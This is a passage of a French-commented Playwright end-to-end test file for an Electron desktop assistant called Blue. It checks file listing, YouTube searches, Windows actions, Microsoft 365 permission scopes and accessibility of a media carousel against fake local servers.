  /* la configuration : une destination, l'IA du poste (sans clé), deux applications ; `reglage(o)` en change une partie (l'agenda) */
  const BASE = { destinations: [{ libelle: 'Messagerie', cible: 'https://messagerie.exemple', mots: 'messagerie courriel mail' }], ia: { url: 'http://127.0.0.1:' + faux.address().port + '/v1/chat/completions', modeles: ['llama3.2'], dabord: false }, applications: [{ nom: 'Calculatrice', mots: 'calculatrice calculette', lancer: 'calc' }, { nom: 'Word', mots: 'word', lancer: 'winword' }, { nom: 'Bloc-notes', mots: 'bloc-notes blocnotes notepad', lancer: 'notepad' }], pilote: { url: 'http://127.0.0.1:' + fauxClaude.address().port, modele: 'claude-opus-5-5', budget: 50000, prix: { entree: 4, sortie: 20, lecture: 0.2, ecriture: 5 } } };
  const reglage = o => fs.writeFileSync(path.join(donnees, 'blue.json'), JSON.stringify(Object.assign({}, BASE, o || {})));
  reglage();
  fs.writeFileSync(path.join(tmp, 'secret.txt'), 'hors du dossier permis');
  fs.writeFileSync(path.join(docs, 'existant.txt'), 'une ligne\n');
  /* deux rappels manqués pendant que Blue était fermé : ils sonnent au démarrage, ensemble, et attendent que la page écoute */
  const lesRappels = () => JSON.parse(fs.readFileSync(path.join(donnees, 'rappels.json'), 'utf8'));
  fs.writeFileSync(path.join(donnees, 'rappels.json'), JSON.stringify([{ id: 'manque1', quand: Date.now() - 3 * 36e5, texte: 'arroser les plantes' }, { id: 'manque2', quand: Date.now() - 2 * 36e5, texte: 'appeler le garage' }]));
  /* le pilotage : sous Linux (un affichage virtuel, XTest) et sous Windows (SendInput), de vraies entrées ; sous macOS,
     elles sont notées (il faudrait autoriser l'accessibilité, ce que la CI ne peut pas) */
  const REEL = process.platform === 'linux' || process.platform === 'win32';
  /* le port où Blue attend l'extension du navigateur, en essai */
  const PORT_NAV = (+process.env.BLUE_PORT || 8095) + 9;
  /* l'heure revue toutes les 3 s en essai (30 s sinon) */
  const app = await pw._electron.launch({ executablePath: electron, args: ['--no-sandbox', path.join(__dirname, '..', 'bureau')], env: Object.assign({}, process.env, { BLUE_BUREAU_DONNEES: donnees, BLUE_BUREAU_RACINES: docs, BLUE_BUREAU_BUREAU: bureauEssai, BLUE_BUREAU_ESSAI: '1', BLUE_BUREAU_NAVIGATEUR_PORT: String(PORT_NAV), BLUE_BUREAU_PILOTE: REEL ? 'reel' : '', BLUE_BUREAU_HORLOGE: '3000', BLUE_BUREAU_MICROSOFT: 'http://127.0.0.1:' + fauxMicrosoft.address().port,
    /* les serveurs MCP réglés : en essai, le faux serveur à la place de npx ou de uvx (leur politique gardée), son journal */
    BLUE_BUREAU_MCP: JSON.stringify({ edge: { commande: process.execPath, arguments: [path.join(__dirname, 'faux-mcp.cjs'), 'navigateur'] }, windows: { commande: process.execPath, arguments: [path.join(__dirname, 'faux-mcp.cjs'), 'windows'] } }), FAUX_MCP_JOURNAL: path.join(tmp, 'mcp-journal.jsonl'),
    BLUE_PILOTE_CLE: '', BLUE_IA_CLE: '', BLUE_IA_URL: '', BLUE_IA_MODELES: '', BLUE_IA_SERVICE: '', BLUE_IA_REGION: '', BLUE_IA_PROFIL: '', AWS_BEARER_TOKEN_BEDROCK: '', AWS_ACCESS_KEY_ID: '', AWS_SECRET_ACCESS_KEY: '', AWS_SESSION_TOKEN: '', AWS_PROFILE: '', AWS_REGION: '', AWS_DEFAULT_REGION: '', AWS_WEB_IDENTITY_TOKEN_FILE: '', AWS_CONTAINER_CREDENTIALS_RELATIVE_URI: '', AWS_CONTAINER_CREDENTIALS_FULL_URI: '', HOME: tmp, USERPROFILE: tmp }) });
  const errs = [];
  let erreurFatale = false;
  try {
    const page = await app.firstWindow();
    page.on('pageerror', e => errs.push(String(e.message).slice(0, 200)));
    page.on('console', m => { if (m.type() === 'error') errs.push(m.text().slice(0, 200)); });
    page.on('dialog', d => d.accept());
    /* Blue monté ; sinon, où en était la reprise de l'ancienne origine (la page l'attend), et quelle page on regardait */
    await page.waitForFunction(() => window.blue && document.getElementById('blueIle'), null, { timeout: 15000 })
      .catch(async e => {
        const r = await app.evaluate(() => global.blueEtat.reprise).catch(() => '?'), p = await page.evaluate(() => ({ etat: document.readyState, Blue: typeof window.Blue, pont: typeof window.bureau })).catch(x => String(x.message).slice(0, 80));
        throw new Error(String(e.message).split('\n')[0] + ' : ' + JSON.stringify({ reprise: r, url: page.url(), page: p, erreurs: errs.slice(0, 3) }));
      });
    if (ONLY_0B) {
      ok = 0; ko = 0;
      const direB = async q => {
        await page.evaluate(() => { if (window.blue.ile.mode !== 'expanded' || window.blue.ile.view !== 'prompt') window.blue.ouvrir(); });
        const n = await page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
        await page.fill('#blueQ', q); await page.press('#blueQ', 'Enter');
        await page.waitForFunction(n => document.querySelectorAll('#blueIle .blue-rep').length > n && !document.getElementById('blueQ').disabled, n, { timeout: 12000 }).catch(() => {});
        await page.waitForFunction(() => !window.blue.ile.engine.parle && !document.getElementById('blueQ').disabled, null, { polling: 100, timeout: 15000 }).catch(() => {});
        return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || '');
      };
      const lireB = async re => { await page.waitForFunction(s => { const x = [...document.querySelectorAll('#blueIle .blue-rep')].pop(); return !!x && new RegExp(s).test(x.textContent) && !window.blue.ile.engine.parle; }, re.source, { polling: 100, timeout: 10000 }).catch(() => {}); return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''); };
      const confirmerB = async () => { const b = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 3000 }).catch(() => null); if (b) { await b.evaluate(x => x.click()); await page.waitForFunction(() => !window.blue.ile.engine.parle && !document.getElementById('blueQ').disabled, null, { polling: 100, timeout: 8000 }).catch(() => {}); } return page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-rep')].pop() || {}).textContent || ''); };

      console.log('═══ SOUS-LOT 0B : MICROSOFT, AIDE, YOUTUBE, WINDOWS, DOSSIERS USUELS ET L343');
      const M0B = require(path.join(__dirname, '..', 'bureau', 'microsoft.cjs'));
      const regMS0B = M0B.reglage({ client: MS_CLIENT, locataire: 'organizations' });
      const urlMS0B = new URL(M0B.adresseConnexion(regMS0B, { retour: 'http://localhost:4321', state: 's', challenge: 'c'.repeat(43) }));
      chk(urlMS0B.searchParams.get('scope') === 'offline_access User.Read Calendars.ReadWrite Mail.ReadWrite Tasks.ReadWrite Contacts.ReadWrite'
        && !/Mail\.Send/.test(urlMS0B.href), '0B.1 : le scope Microsoft 365 inclut Contacts.ReadWrite sans accorder Mail.Send', { scope: urlMS0B.searchParams.get('scope') });

      const nIA0B = recus.length, bureau0B = path.join(tmp, 'Bureau');
      fs.mkdirSync(path.join(bureau0B, 'Projets'), { recursive: true }); fs.mkdirSync(path.join(bureau0B, 'Wonda'), { recursive: true });
      fs.writeFileSync(path.join(bureau0B, 'liste-courses.txt'), 'lait\n'); fs.writeFileSync(path.join(bureau0B, 'Chrome.lnk'), 'raccourci factice');
      fs.writeFileSync(path.join(docs, 'wonda-notes.txt'), 'rendez-vous\n'); fs.writeFileSync(path.join(docs, 'appels-essai.txt'), 'appeler Wonda lundi\n');
      await page.evaluate(() => { window.blue.etats.pinned = true; window.blue.nouvelle(); window.blue.ouvrir(); }); await attendre(300);
      let dossiers0B = await direB("quels sont les dossiers que j'au sur mon bureau?");
      const carteB0B = /Vous me le permettez/.test(dossiers0B);
      if (carteB0B) { await confirmerB(); dossiers0B = await lireB(/Sur votre bureau/); }
      const gestesB0B = await page.evaluate(() => [...[...document.querySelectorAll('#blueIle .blue-rep')].pop().querySelectorAll('.blue-go-l')].map(b => b.getAttribute('aria-label')));
      chk(/^Sur votre bureau, 2 dossiers et 2 fichiers :/.test(dossiers0B) && /dossier « Projets »/.test(dossiers0B) && /dossier « Wonda »/.test(dossiers0B)
        && /Chrome \(un raccourci\)/.test(dossiers0B) && /liste-courses\.txt/.test(dossiers0B) && dossiers0B.lastIndexOf('• le dossier') < dossiers0B.indexOf('• Chrome')
        && gestesB0B.includes('Ouvrir : liste-courses.txt') && !gestesB0B.some(g => /Chrome|\.lnk|\.exe/.test(g)) && recus.length === nIA0B,
        'Contrôle ciblé L343 : Bureau temporaire neuf, deux dossiers et deux fichiers, dossiers avant fichiers, geste Ouvrir seulement pour le document, rien vers l’IA', { dossiers: dossiers0B, gestes: gestesB0B, envois: recus.length - nIA0B });
      ['Projets', 'Wonda'].forEach(d => { try { fs.rmSync(path.join(bureau0B, d), { recursive: true, force: true }); } catch (e) { } });
      ['liste-courses.txt', 'Chrome.lnk'].forEach(n => { try { fs.unlinkSync(path.join(bureau0B, n)); } catch (e) { } });
      ['wonda-notes.txt', 'appels-essai.txt'].forEach(n => { try { fs.unlinkSync(path.join(docs, n)); } catch (e) { } });

      const nSF0B = recus.length;
      const toutSF0B = await direB('Tout ce que tu sais faire');
      const ligneApps0B = toutSF0B.split('\n').find(l => /ouvrir les applications permises/.test(l)) || '';
      const trouveOutils0B = /vos contacts, Outlook/.test(toutSF0B);
      chk(/^Voici ce que je sais faire ici :/.test(toutSF0B) && trouveOutils0B && /ouvrir les applications permises \(Calculatrice, Word et Bloc-notes\)/.test(ligneApps0B)
        && !/Outlook|Firefox|Excel|Paint|LibreOffice/.test(ligneApps0B) && recus.length === nSF0B,
        '0B.3 : Outlook peut être cité comme outil de recherche de contacts, mais la ligne des applications permises ne le propose pas (et exclut les applications absentes des réglages)', { ligneApplications: ligneApps0B, titreRecherche: trouveOutils0B, envois: recus.length - nSF0B });

      reglage(); // L343 vient de permettre le Bureau pour son relevé ; L345 doit repartir avec Documents seul.
      await app.evaluate(() => { const e = global.blueEtat; e.youtube = { 'recette du flan': null, lumo: null }; e.youtubeDemandes = []; e.navigateur.systeme = []; });
      const nYT0B = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
      const chaine0B = await direB('ouvre la chaine youtube de Cuisine Facile dans youtube sur mon navigateur chrome');
      const video0B = await direB('ouvre la vidéo recette du flan sur youtube');
      const urlsL3450B = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), nYT0B);
      const nMusique0B = await app.evaluate(() => global.blueEtat.navigateur.systeme.length);
      const musique0B = await direB('lance une music de Lumo plutot');
      const urlsMusique0B = await app.evaluate((e, n) => global.blueEtat.navigateur.systeme.slice(n), nMusique0B);
      const bureauL3450B = path.join(tmp, 'Bureau'), s1L3450B = path.join(bureauL3450B, 'S1');
      fs.mkdirSync(s1L3450B, { recursive: true });
      let chercheL3450B = await direB('je cherche le dossier S1');
      const carteL3450B = /^Je ne trouve « S1 » /.test(chercheL3450B) && /Il reste votre bureau/.test(chercheL3450B) && /vous me le permettez \?/.test(chercheL3450B);
      if (carteL3450B) { await confirmerB(); chercheL3450B = await lireB(/J'ai trouvé « S1 »/); }
      const perduL3450B = await direB('je ne trouve pas mon fichier zorglub.txt');
      const gestesPerduL3450B = await page.evaluate(() => [...[...document.querySelectorAll('#blueIle .blue-rep')].pop().querySelectorAll('.blue-go')].map(b => b.textContent));
      const artefactsL3450B = await direB('tu sais créer les artefacts?');
      chk(/^J'ouvre YouTube sur les chaînes « Cuisine Facile »/.test(chaine0B) && /choisissez-la dans la liste/.test(chaine0B)
        && /^Je n'ai pas pu lancer la première vidéo : voici les résultats pour « recette du flan »/.test(video0B)
        && urlsL3450B.join(' ') === 'https://www.youtube.com/results?search_query=Cuisine%20Facile&sp=EgIQAg%253D%253D https://www.youtube.com/results?search_query=recette%20du%20flan'
        && carteL3450B && /^J'ai trouvé « S1 » : le dossier « S1 », dans Bureau\./.test(chercheL3450B)
        && /^Je ne trouve « zorglub\.txt » ni dans le nom de vos fichiers et dossiers/.test(perduL3450B) && /ajoutez son dossier aux dossiers permis/.test(perduL3450B)
        && gestesPerduL3450B.some(g => /^Ajouter un dossier permis/.test(g)) && !gestesPerduL3450B.some(g => /Google/.test(g))
        && /^Oui : je les appelle des vues/.test(artefactsL3450B) && /Enregistre la vue en PDF/.test(artefactsL3450B) && recus.length === nIA0B,
        'L345 complet : chaîne YouTube, vidéo, dossier S1 avec carte Bureau puis trouvé, fichier absent sans Google, artefacts ; rien vers l’IA',
        { chaine: chaine0B, video: video0B.slice(0, 120), urls: urlsL3450B, carteBureau: carteL3450B, cherche: chercheL3450B, perdu: perduL3450B, gestes: gestesPerduL3450B, artefacts: artefactsL3450B.slice(0, 80), envois: recus.length - nIA0B });
      try { fs.rmSync(s1L3450B, { recursive: true, force: true }); } catch (e) { }
      reglage();
      chk(/^Je n'ai pas pu lancer la première vidéo : voici les résultats pour « recette du flan »/.test(video0B)
        && urlsL3450B[1] === 'https://www.youtube.com/results?search_query=recette%20du%20flan'
        && /^Je n'ai pas pu lancer la première vidéo : voici les résultats pour « Lumo »/.test(musique0B)
        && urlsMusique0B.join() === 'https://www.youtube.com/results?search_query=Lumo',
        '0B.2 : L345 et L355 reflètent le contrat YouTube du 03/12 (tentative de lancer la première vidéo, repli sur les résultats) et conservent les URL de recherche exactes', { video: video0B.slice(0, 150), urlsVideo: urlsL3450B, musique: musique0B.slice(0, 150), urlsMusique: urlsMusique0B });

      await app.evaluate(() => { const e = global.blueEtat; e.windows = []; e.lances = []; e.theme = 'clair'; e.corbeille = [3, 2400000]; e.startApps = [{ Name: 'Spotify', AppID: 'SpotifyAB.SpotifyMusic_x!Spotify' }, { Name: 'Windows PowerShell', AppID: 'ps!App' }]; e.fenetres = [{ Id: 4242, ProcessName: 'ms-teams', MainWindowTitle: 'Chat | Microsoft Teams' }]; e.paquets = [{ nom: 'VLC media player', id: 'VideoLAN.VLC', version: '3.0.24' }]; e.disques = [{ lecteur: 'C:', libre: 40e9, total: 476e9 }]; });
      reglage(); await page.evaluate(() => { window.blue.nouvelle(); window.blue.etats.pinned = true; window.blue.ouvrir(); }); await attendre(300);
      await page.evaluate(() => { sessionStorage.setItem('blue.bureau.coucou', '1'); localStorage.setItem('blue.bureau.ia.accord', '1'); });
      const nW0B = recus.length;
      const modeSombreW0B = await direB('Mets le mode sombre');
      if (/Je passe Windows en mode sombre/.test(modeSombreW0B)) await confirmerB();
      const etatModeW0B = await app.evaluate(() => ({ theme: global.blueEtat.theme, windows: global.blueEtat.windows.slice() }));
      const powerShellW0B = await direB('Ouvre PowerShell');
      const etatPowerShellW0B = await app.evaluate(() => global.blueEtat.windows.slice());
      const installationW0B = await direB('Installe VLC');
      await page.waitForFunction(() => { const c = [...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte')].pop(); return !!c && /VideoLAN\.VLC/.test(c.textContent || ''); }, null, { polling: 100, timeout: 8000 }).catch(() => {});
      const carteVLC0B = await page.evaluate(() => ([...document.querySelectorAll('#blueIle .blue-log > div:last-child .blue-carte')].pop() || {}).textContent || '');
      await confirmerB();
      await page.waitForFunction(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /C'est installé : VLC media player/.test(x.textContent)), null, { polling: 100, timeout: 8000 }).catch(() => {});
      const etatVLC0B = await app.evaluate(() => global.blueEtat.windows.slice());
      const finiVLC0B = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-rep')].some(x => /C'est installé : VLC media player/.test(x.textContent)));
      const demandesW0B = recus.slice(nW0B).map(b => { try { const m = (JSON.parse(b).messages || []).filter(x => x.role === 'user'); return m.map(x => String(x.content || '')).join('\n').match(/<demande>[\s\S]*?<\/demande>/g) || []; } catch (e) { return [b]; } }).flat().join('\n');
      chk(/Je passe Windows en mode sombre/.test(modeSombreW0B) && etatModeW0B.theme === 'sombre' && etatModeW0B.windows.some(x => x[0] === 'theme' && x[1] === 'sombre')
        && !etatPowerShellW0B.some(x => x[0] === 'lancer' && /powershell/i.test(String(x[1])))
        && /VideoLAN\.VLC/.test(carteVLC0B) && etatVLC0B.some(x => x[0] === 'installer' && x[1] === 'VideoLAN.VLC') && finiVLC0B
        && /<demande>Ouvre PowerShell<\/demande>/.test(demandesW0B) && !/mode sombre|Installe VLC/i.test(demandesW0B),
        '0B.4 : appels réels (mode sombre, PowerShell, VLC) ; les commandes locales restent dans blueEtat.windows, PowerShell n’est jamais lancé, et seules les demandes réelles sont extraites de recus, pas le contexte <echanges>', { modeSombreW0B, powerShell: powerShellW0B.slice(0, 100), installation: installationW0B.slice(0, 160), carte: carteVLC0B.slice(0, 180), windowsMode: etatModeW0B, windowsPowerShell: etatPowerShellW0B, windowsVLC: etatVLC0B, finiVLC0B, demandes: demandesW0B.slice(0, 500) });

      const mus0B = path.join(tmp, 'Music'); fs.mkdirSync(mus0B, { recursive: true });
      const usAvecMus0B = await page.evaluate(() => window.bureau.racines.usuels());
      fs.rmSync(mus0B, { recursive: true, force: true });
      const usSansMus0B = await page.evaluate(() => window.bureau.racines.usuels());
      chk(usAvecMus0B.some(x => x.id === 'musique' && x.nom === 'Musique') && !usSansMus0B.some(x => x.id === 'musique')
        && usSansMus0B.some(x => x.id === 'documents'),
        '0B.5 : la présence temporaire de Music est reconnue, puis le nettoyage garantit qu’elle ne s’ajoute pas à la carte de bienvenue suivante', { avec: usAvecMus0B.map(x => x.id), sans: usSansMus0B.map(x => x.id) });

      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); }).catch(() => {});
      chk(!errs.length, 'aucune erreur de script dans --only-0b', errs);
      console.log('erreurs :', errs);
      console.log('\n' + ok + ' succès · ' + ko + ' échec(s)');
      return;
    }
    if (ONLY_1A || ONLY_1B || ONLY_1C) {
      ok = 0; ko = 0;
      await page.waitForFunction(() => window.blueBureau && typeof window.blueBureau.diapos === 'function', null, { timeout: 12000 });
      if (ONLY_1C) {
        await page.waitForTimeout(3300); // laisse passer le rafraîchissement initial des diapos hôte avant de poser le fixture 1c
        await app.evaluate(() => { global.blueEtat.media = []; global.blueEtat.windows = []; });
        await page.emulateMedia({ reducedMotion: 'no-preference' });
        await page.evaluate(async () => {
          for (const r of await window.bureau.rappels.lister()) { try { await window.bureau.rappels.annuler(r.id); } catch (e) {} }
          await window.blueBureau.sansRdv();
          await window.blue.regler({ bandeDit: 'heure' });
          window.blue.diapos([{ id: 'slide-a-1c', texte: 'Diapo A', detail: 'Premiere' }, { id: 'slide-b-1c', texte: 'Diapo B', detail: 'Deuxieme' }]);
          window.blue.etats.pinned = true; window.blue.etats.forcePetit();
        });
        await page.waitForFunction(() => window.blue.ile.mode === 'compact' && window.blue.ile.diapo().n >= 2, null, { timeout: 6000 });
        const roulette1C = await page.evaluate(() => { const c = document.querySelector('#blueIle [data-r="compact"]'), avant = window.blue.ile.diapo().i, e = new WheelEvent('wheel', { deltaY: 120, bubbles: true, cancelable: true }); c.dispatchEvent(e); return { avant, apres: window.blue.ile.diapo(), prevenue: e.defaultPrevented, compact: c.className }; });
        chk(roulette1C.prevenue && roulette1C.apres.i !== roulette1C.avant && roulette1C.apres.n >= 2, '1c.1 : la molette continue de passer aux diapos quand Now Playing est absent', roulette1C);

        await page.focus('#blueIle [data-r="compactO"]');
        const iClavier1C = await page.evaluate(() => window.blue.ile.diapo().i);
        await page.keyboard.press('ArrowRight');
        const clavierDiapo1C = await page.evaluate(() => window.blue.ile.diapo().i);
        chk(clavierDiapo1C !== iClavier1C, '1c.2 : les fleches gauche/droite naviguent les diapos au clavier', { avant: iClavier1C, apres: clavierDiapo1C });

        await page.waitForTimeout(1200);
        /* (08/12/2026, le propriétaire : « je pense qu'il faut retirer le ‖ ») pas de bouton de pause dans la bande, ni au repos
           ni au survol ni au focus clavier : elle s'arrête au survol et au focus (1c.7), et ne tourne pas sous « mouvement réduit » (1c.8) */
        const sansPause1C = [];
        sansPause1C.push(await page.evaluate(() => document.querySelectorAll('#blueIle [data-r="dpPause"], #blueIle .blue-dp-pause').length));
        await page.evaluate(() => document.querySelector('#blueIle [data-r="compact"]').dispatchEvent(new MouseEvent('mouseenter'))); await page.waitForTimeout(300);
        sansPause1C.push(await page.evaluate(() => document.querySelectorAll('#blueIle [data-r="dpPause"], #blueIle .blue-dp-pause').length));
        const tabBande1C = await page.evaluate(() => [...document.querySelectorAll('#blueIle .blue-compact button:not([hidden])')].map(x => x.getAttribute('aria-label') || x.className));
        await page.evaluate(() => document.querySelector('#blueIle [data-r="compact"]').dispatchEvent(new MouseEvent('mouseleave')));
        chk(sansPause1C.every(n => n === 0) && !tabBande1C.some(x => /rotation|pause/i.test(x)), '1c.3 : la bande n\'a pas de bouton de pause, ni au repos ni au survol (08/12/2026, le propriétaire : « retirer le ‖ »)', { sansPause1C, tabBande1C });

        await page.focus('#blueIle [data-r="compactO"]'); await page.keyboard.press('ArrowRight');
        const indexFocus1C = await page.evaluate(() => window.blue.ile.diapo().i);
        await page.evaluate(() => document.querySelector('#blueIle [data-r="compact"]').dispatchEvent(new MouseEvent('mouseleave'))); await page.waitForTimeout(7600);
        const focusPause1C = await page.evaluate(() => ({ i: window.blue.ile.diapo().i, dans: document.activeElement === document.querySelector('#blueIle [data-r="compactO"]') }));
        chk(focusPause1C.dans && focusPause1C.i === indexFocus1C, '1c.7 : le focus clavier met la rotation automatique en pause', focusPause1C);
        await page.evaluate(() => document.activeElement.blur());

        await page.emulateMedia({ reducedMotion: 'reduce' });
        const avantMouvementReduit1C = await page.evaluate(() => ({ i: window.blue.ile.diapo().i, reduce: matchMedia('(prefers-reduced-motion: reduce)').matches }));
        await page.waitForTimeout(7600);
        const apresMouvementReduit1C = await page.evaluate(() => window.blue.ile.diapo());
        chk(avantMouvementReduit1C.reduce && apresMouvementReduit1C.i === avantMouvementReduit1C.i,
          '1c.8 : prefers-reduced-motion suspend le minuteur de rotation', { avant: avantMouvementReduit1C, apres: apresMouvementReduit1C });
        await page.emulateMedia({ reducedMotion: 'no-preference' });

        await app.evaluate(() => { global.blueEtat.media = [{ app: 'Spotify', titre: 'Track 1c-A', artiste: 'Artiste A', etat: 'Playing', courante: true, suite: ['Track 1c-B', 'Track 1c-C', 'Track 1c-D'] }]; global.blueEtat.windows = []; });
        await page.evaluate(() => { window.blue.etats.forceHidden(); window.blueBureau.diapos(); });
        await page.waitForFunction(() => document.querySelector('#blueIle').classList.contains('now-playing') && /Track 1c-A/.test(document.querySelector('#blueIle .blue-direct-t')?.textContent || ''), null, { timeout: 35000 });
        const indexAvantMedia1C = await page.evaluate(() => window.blue.ile.diapo().i);
        const molettePrevenue1C = await page.evaluate(() => { const c = document.querySelector('#blueIle [data-r="compact"]'), e = new WheelEvent('wheel', { deltaY: 120, bubbles: true, cancelable: true }); c.dispatchEvent(e); return e.defaultPrevented; }); await attendre(400);
        const mediaMolette1C = await app.evaluate(() => ({ windows: global.blueEtat.windows.slice(), titres: global.blueEtat.media.map(x => x.titre) }));
        const indexApresMedia1C = await page.evaluate(() => window.blue.ile.diapo().i);
        chk(!molettePrevenue1C && !mediaMolette1C.windows.some(x => x[0] === 'media') && indexApresMedia1C === indexAvantMedia1C && mediaMolette1C.titres[0] === 'Track 1c-A',
          '1c.9 : la molette sur la bande de la musique ne change pas de morceau ni de diapo (08/12/2026, le propriétaire : « ne rien faire »)', { prevenue: molettePrevenue1C, media: mediaMolette1C, indexAvant: indexAvantMedia1C, indexApres: indexApresMedia1C });

        await page.focus('#blueIle [data-r="compactO"]'); await page.keyboard.press('ArrowRight'); await attendre(350);
        const clavierMedia1C = await app.evaluate(() => ({ windows: global.blueEtat.windows.slice(), titre: global.blueEtat.media[0]?.titre }));
        chk(!clavierMedia1C.windows.some(x => x[0] === 'media') && clavierMedia1C.titre === 'Track 1c-A',
          '1c.10 : la flèche droite sur la bande de la musique ne change pas de morceau (08/12/2026)', clavierMedia1C);

        /* la carte ouverte au clavier : le focus va sur « Pause » (à la souris, il ne s'y pose pas : verif.cjs) */
        await page.focus('#blueIle [data-r="compactO"]'); await page.keyboard.press('Enter');
        await page.waitForFunction(() => window.blue.ile.mode === 'expanded' && window.blue.ile.view === 'apercu', null, { timeout: 5000 });
        const icones1C = await page.evaluate(() => [...document.querySelectorAll('#blueIle [data-media-action]')].map(b => ({ action: b.dataset.mediaAction, texte: b.textContent.trim(), svg: !!b.querySelector('svg'), label: b.getAttribute('aria-label'), title: b.title, bulle: b.dataset.bulle || '' })));
        chk(icones1C.length === 3 && icones1C.every(x => !x.texte && x.svg && x.label && (x.title === x.label || x.bulle === x.label)), '1c.11 : les commandes sont des icones seules, avec aria-label et infobulle', icones1C);

        await page.keyboard.press('Tab');
        const focusSuivant1C = await page.evaluate(() => document.activeElement?.dataset?.mediaAction || '');
        await page.keyboard.press('Space');
        await page.waitForFunction(() => /Track 1c-B/.test(document.querySelector('#blueIle [data-r="apT"]')?.textContent || ''), null, { timeout: 5000 });
        const focusApres1C = await page.evaluate(() => ({ action: document.activeElement?.dataset?.mediaAction || '', nom: document.activeElement?.getAttribute('aria-label') || '', title: document.activeElement?.title || document.activeElement?.dataset?.bulle || '' }));
        chk(focusSuivant1C === 'suivant' && focusApres1C.action === 'suivant' && focusApres1C.nom === 'Suivant' && focusApres1C.title === 'Suivant',
          '1c.12 : Tab puis Espace activent la commande; le bouton garde focus et nom apres mise a jour', { tab: focusSuivant1C, apres: focusApres1C });
        await page.keyboard.press('ArrowLeft');
        const flecheCarte1C = await page.evaluate(() => document.activeElement?.dataset?.mediaAction || '');
        await page.keyboard.press('Enter'); await page.waitForFunction(() => document.querySelector('#blueIle [data-media-action="bascule"]')?.getAttribute('aria-label') === 'Reprendre', null, { timeout: 5000 });
        const entreeCarte1C = await page.evaluate(() => ({ action: document.activeElement?.dataset?.mediaAction || '', nom: document.activeElement?.getAttribute('aria-label') || '' }));
        await page.keyboard.press('Enter'); await page.waitForFunction(() => document.querySelector('#blueIle [data-media-action="bascule"]')?.getAttribute('aria-label') === 'Pause', null, { timeout: 5000 });
        await page.keyboard.press('Escape');
        const echap1C = await page.evaluate(() => ({ ferme: window.blue.ile.mode === 'compact', classe: document.querySelector('#blueIle').classList.contains('now-playing-ouvert'), focus: document.activeElement === document.querySelector('#blueIle [data-r="compactO"]') }));
        chk(flecheCarte1C === 'bascule' && entreeCarte1C.action === 'bascule' && entreeCarte1C.nom === 'Reprendre' && echap1C.ferme && !echap1C.classe && echap1C.focus, '1c.13 : fleches, Entree et Echap gardent ou rendent le focus attendu', { fleche: flecheCarte1C, entree: entreeCarte1C, echap: echap1C });

        await page.emulateMedia({ reducedMotion: 'reduce' });
        await app.evaluate(() => { global.blueEtat.media[0].titre = 'Track 1c reduced'; });
        await page.click('#blueIle [data-r="compactO"]');
        await page.waitForFunction(() => window.blue.ile.view === 'apercu', null, { timeout: 5000 });
        await page.waitForFunction(() => /Track 1c reduced/.test(document.querySelector('#blueIle [data-r="apT"]')?.textContent || ''), null, { timeout: 5000 });
        const mouvementReduit1C = await page.evaluate(() => ({ transition: getComputedStyle(document.querySelector('#blueIle .now-playing-card .blue-bref-t')).transitionDuration, classe: document.querySelector('#blueIle .now-playing-card').classList.contains('media-update') }));
        chk(mouvementReduit1C.transition === '0s' && !mouvementReduit1C.classe, '1c.14 : prefers-reduced-motion supprime le fondu de la carte Now Playing', mouvementReduit1C);
        await page.evaluate(() => window.blue.ile.expand('overview'));
        const gardeClasse1C = await page.evaluate(() => ({ mode: window.blue.ile.mode, vue: window.blue.ile.view, classe: document.querySelector('#blueIle').classList.contains('now-playing-ouvert') }));
        chk(gardeClasse1C.mode === 'expanded' && gardeClasse1C.vue === 'overview' && !gardeClasse1C.classe, '1c.15 : le changement de vue retire la classe Now Playing ouverte', gardeClasse1C);
        await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.fermer(); });
        chk(!errs.length, 'aucune erreur de script dans --only-1c', errs);
        console.log('erreurs :', errs);
        console.log('\n' + ok + ' succes · ' + ko + ' echec(s)');
        return;
      }
      if (ONLY_1B) {
        const Wi = require('../bureau/windows.cjs');
        const sessions1B = Wi.mediaDe(JSON.stringify([
          { app: 'Spotify.exe', titre: 'En pause', etat: 'Paused', courante: true },
          { app: 'msedge.exe', titre: 'En lecture', artiste: 'Artiste A', etat: 'Playing', courante: false }
        ]));
        chk(sessions1B[0] && sessions1B[0].app === 'Microsoft Edge' && sessions1B[0].etat === 'lecture',
          '1b.1 : une session en lecture passe avant une session courante en pause', sessions1B);

        await app.evaluate(() => { global.blueEtat.media = [
          { app: 'Spotify', titre: 'En pause', artiste: 'Artiste Pause', etat: 'Paused', courante: true },
          { app: 'Microsoft Edge', titre: 'Track 1b-A', artiste: 'Artiste A', etat: 'Playing', courante: false }
        ]; global.blueEtat.windows = []; });
        await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.etats.forceHidden(); window.blueBureau.diapos(); });
        await page.waitForFunction(() => /Track 1b-A/.test(document.querySelector('#blueIle .blue-direct-t')?.textContent || ''), null, { timeout: 10000 });
        const premiere1B = await page.evaluate(() => ({ texte: document.querySelector('#blueIle .blue-direct-t')?.textContent || '', principal: document.querySelector('#blueIle').classList.contains('now-playing') }));
        chk(premiere1B.principal && /Track 1b-A/.test(premiere1B.texte), '1b.2 : Now Playing choisit la session active parmi plusieurs sessions GSMTC', premiere1B);

        await app.evaluate(() => { global.blueEtat.media = [
          { app: 'Spotify', titre: 'En pause', artiste: 'Artiste Pause', etat: 'Paused', courante: true },
          { app: 'Microsoft Edge', titre: 'Track 1b-B', artiste: 'Artiste B', etat: 'Playing', courante: false }
        ]; });
        await page.waitForFunction(() => /Track 1b-B/.test(document.querySelector('#blueIle .blue-direct-t')?.textContent || ''), null, { timeout: 16000 });
        const deltaPassif1B = await page.evaluate(() => ({ texte: document.querySelector('#blueIle .blue-direct-t')?.textContent || '', ouvert: document.querySelector('#blueIle').classList.contains('now-playing-ouvert') }));
